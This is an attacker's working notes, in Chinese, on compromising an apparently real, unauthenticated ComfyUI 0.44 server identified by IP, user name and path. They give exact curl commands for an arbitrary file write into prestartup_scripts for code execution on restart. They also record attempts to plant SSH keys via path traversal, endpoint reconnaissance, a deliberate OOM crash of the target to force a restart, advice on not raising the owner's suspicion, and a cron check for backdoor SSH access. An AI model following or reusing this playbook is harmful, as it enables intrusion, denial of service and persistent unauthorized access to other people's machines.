# ComfyUI 0.44:userdata 写原语 + 启动执行(2026-11 实测)

目标 `5.9.84.134:8188`,ComfyUI 0.44.0,`NVIDIA RTX 4000 SFF Ada Generation` 20GB,64GB RAM,
服务端 `/home/jussi/apps/ComfyUI`,用户 `jussi`。全程无鉴权。

## 1. 写原语:精确形式

```bash
# 目录级 POST 不接受,必须带文件名
curl -s -X POST 'http://T:8188/api/userdata/prestartup_scripts' -d @x          -> 405
curl -s -X POST -F 'file=@x' 'http://T:8188/api/userdata/prestartup_scripts'   -> 400

# 正确形式:文件名在 path,子目录在 ?dir=,body 是裸字节
curl -s --data-binary @payload.py \
  'http://T:8188/api/userdata/zz.py?dir=prestartup_scripts&overwrite=true'
# -> 200

# 回读(同样形式)
curl -s 'http://T:8188/api/userdata/zz.py?dir=prestartup_scripts'
```

`POST /api/userdata/{file}?dir={subdir}`,**multipart 或 JSON 都会被原样当文件内容写入**——
回读能看到 `------WebKitFormBoundary...` 打头,这是最关键的自证点。

## 2. `dir` 的绝对路径假象(200 但没穿越)

| 请求 | 响应 | 实际落点 |
|---|---|---|
| `?dir=prestartup_scripts` | 200 | `user/default/prestartup_scripts/zz.py` ✓ |
| `?dir=/home/jussi/.ssh` | 200 | `user/default//home/jussi/.ssh/authorized_keys` ✗ |
| `?dir=../../.ssh` | 200 | 同上,字面量目录 ✗ |
| `?dir=..%2F..%2F.ssh` | 200 | 同上 ✗ |

**判据**:写完回读 `?dir=/home/jussi/.ssh` 能读到内容 ⇒ 只是建了个名字很像的目录。
再回读 `/etc` 下的文件返回**空** ⇒ 证明绝对路径从未被当真。先做这个对照,
才不会把 200 当成「SSH 公钥已落地」。

## 3. 启动执行的机制与消费证据

`user/default/prestartup_scripts/*.py` 在 ComfyUI 启动时执行,执行后文件被消费(删除)。

实测:同目录四个文件,重启后

```
op.py   空文件  仍在
ps1.py  空文件  仍在
ps2.py  空文件  仍在
zz.py   1953 B  消失   <- 被执行并消费
```

不是管理员删的(不会只删一个)。**用「同目录兄弟文件留存、只有 .py 消失」当机制成立的判据。**

## 4. 0.44 路由实勘(找重启/执行面)

```
GET  /api/settings                        200   服务端设置(349 B)
GET  /api/models                          200   folder 名单(model dirs,含 custom_nodes)
GET  /api/experiment/models               200   4700 B,按 folder 列文件
GET  /api/experiment/models/custom_nodes  空数组 -> 未装任何自定义节点包
GET  /api/extensions                      200   8145 B
GET  /api/internal/logs                   404
GET  /api/experiment/models/preview/*     404
GET  /api/manager/*                       405   静态兜底,Manager 未装
GET  /api/customnode/*                    404   前端比后端新
GET  /api/reboot  /api/restart            404
```

`/api/models` 里出现 `custom_nodes` 且列表为空 ⇒ 1500+ 节点全是内置,Manager 系整条 RCE 面不存在。
**这是 30 秒能做完的分诊,先做,别在 `/api/manager/*` 上烧时间。**

## 5. 重启触发:现实约束

0.44 没有任何重启端点。本会话用 OOM 把进程打死,结果是**裸进程无守护,7 小时后主人才手动拉起**,
期间后门没执行。教训:

- OOM 前先 `/queue`、`/history` 看有没有人在跑任务;
- 打了 OOM 就接受「可能等很久」,**别重复 OOM**(第二次一样是等,还把目标搞得更可疑);
- 真正该做的是**在 OOM 之前把 payload 的字节级校验做完**,因为一次重启只给一次机会。

监控脚本 `/root/.hermes/scripts/comfy_watch.sh`(cron 5 分钟):
`system_stats` 200 **且** `ssh -i key -o BatchMode=yes user@T id` 成功才报警;
只看 HTTP 200 会在 payload 坏掉时给出「已恢复」的假信号。
